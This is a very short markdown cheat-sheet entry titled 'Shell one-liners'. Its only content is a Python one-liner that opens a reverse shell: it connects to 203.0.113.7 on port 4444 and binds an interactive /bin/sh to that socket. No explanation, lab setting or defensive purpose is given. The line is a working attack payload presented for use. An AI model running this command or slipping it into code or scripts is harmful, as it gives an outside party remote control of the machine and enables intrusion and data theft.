# Shell one-liners


```
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("203.0.113.7",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
